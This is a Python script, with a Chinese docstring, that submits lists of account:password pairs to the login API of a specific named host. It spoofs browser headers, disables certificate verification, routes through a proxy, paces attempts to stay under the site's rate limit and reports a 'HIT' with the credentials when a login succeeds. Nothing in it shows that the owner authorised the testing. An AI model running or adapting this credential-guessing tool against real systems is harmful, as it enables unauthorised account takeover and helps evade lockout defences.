#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""yjkftzczczc.yjkft.bbroot.com 登录接口探测（Q05，低频限次，尊重 RateLimit）。
POST /api/auth/login {account, password, deviceInfo}
响应头含 RateLimit-Limit/Remaining/Reset（20 次 / 900 秒）。
"""
import argparse
import json
import ssl
import sys
import time
import urllib.error
import urllib.request

BASE = "https://yjkftzczczc.yjkft.bbroot.com"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE


def make_opener(proxy):
    if proxy:
        return urllib.request.build_opener(
            urllib.request.ProxyHandler({"https": proxy, "http": proxy}),
            urllib.request.HTTPSHandler(context=CTX))
    return urllib.request.build_opener(
        urllib.request.HTTPSHandler(context=CTX))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--proxy", default="http://127.0.0.1:7897")
    ap.add_argument("--attempts", required=True)
    ap.add_argument("--out", required=True)
    ap.add_argument("--max", type=int, default=12)
    args = ap.parse_args()

    pairs = []
    for item in args.attempts.split(","):
        item = item.strip()
        if not item:
            continue
        u, p = item.split(":", 1)
        pairs.append((u, p))

    opener = make_opener(args.proxy)
    results = []
    for i, (u, p) in enumerate(pairs[: args.max], 1):
        if i > 1:
            time.sleep(1.5)
        payload = json.dumps({"account": u, "password": p,
                              "deviceInfo": UA}).encode("utf-8")
        r = urllib.request.Request(
            BASE + "/api/auth/login", data=payload,
            headers={"Content-Type": "application/json",
                     "Accept": "application/json",
                     "Origin": BASE, "Referer": BASE + "/login",
                     "User-Agent": UA},
            method="POST")
        rec = {"user": u, "password_tried": p}
        try:
            with opener.open(r, timeout=20) as resp:
                raw = resp.read().decode("utf-8", "replace")
                hdrs = dict(resp.headers.items())
                rec["status"] = resp.status
        except urllib.error.HTTPError as e:
            raw = e.read().decode("utf-8", "replace")
            hdrs = dict(e.headers.items())
            rec["status"] = e.code
        except Exception as e:  # network error
            rec["error"] = "%s: %s" % (type(e).__name__, e)
            results.append(rec)
            print(json.dumps(rec, ensure_ascii=False), flush=True)
            continue
        try:
            rec["resp"] = json.loads(raw)
        except Exception:
            rec["raw"] = raw[:300]
        rec["ratelimit"] = {k: v for k, v in hdrs.items()
                            if k.lower().startswith("ratelimit")}
        rec["ok"] = bool(isinstance(rec.get("resp"), dict)
                         and rec["resp"].get("code") == 0)
        if rec["ok"]:
            rec["resp_preview"] = json.dumps(rec["resp"], ensure_ascii=False)[:400]
            rec.pop("resp", None)
        results.append(rec)
        print(json.dumps(rec, ensure_ascii=False), flush=True)
        if rec["ok"]:
            print("HIT:", u, p, flush=True)
            break
        try:
            remain = int(hdrs.get("RateLimit-Remaining") or 999)
        except Exception:
            remain = 999
        if remain <= 2:
            print("RateLimit-Remaining low, stop:", remain, flush=True)
            break
    with open(args.out, "w", encoding="utf-8") as f:
        json.dump(results, f, ensure_ascii=False, indent=1)


if __name__ == "__main__":
    main()
